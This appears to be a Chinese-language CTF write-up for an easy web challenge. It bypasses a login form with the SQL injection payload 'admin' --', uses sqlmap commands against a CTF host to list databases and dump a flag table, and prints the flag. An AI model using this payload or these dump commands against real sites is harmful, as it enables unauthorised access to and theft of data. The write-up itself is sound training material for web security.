---
title: "Web Challenge：SQL Injection Basics"
date: 2026-06-03
tags: ["web", "sqli", "CTF"]
categories: ["ctf"]
draft: false
---

## 題目資訊

- **競賽**：範例 CTF 2026
- **分類**：Web
- **分數**：100 pts
- **難度**：Easy

## 題目描述

登入頁面有一個可疑的輸入框，試試能不能繞過驗證。

## 解題過程

### 1. 初步觀察

打開登入頁面，看到 username / password 兩個欄位。

先試試萬用 payload：

```
username: admin' --
password: anything
```

### 2. 確認漏洞

回應直接進入後台，確認是 SQL Injection。

### 3. 取得 flag

用 sqlmap 自動化取出資料：

```bash
sqlmap -u "http://target.ctf/login" \
  --data="username=admin&password=test" \
  --dbs
```

找到 `flag` 資料表後：

```bash
sqlmap -u "http://target.ctf/login" \
  --data="username=admin&password=test" \
  -D ctfdb -T flag --dump
```

## Flag

```
FLAG{sql_1nj3ct10n_1s_class1c}
```

## 心得

基礎 SQLi，重點在認識 `--` 注解符號的作用。
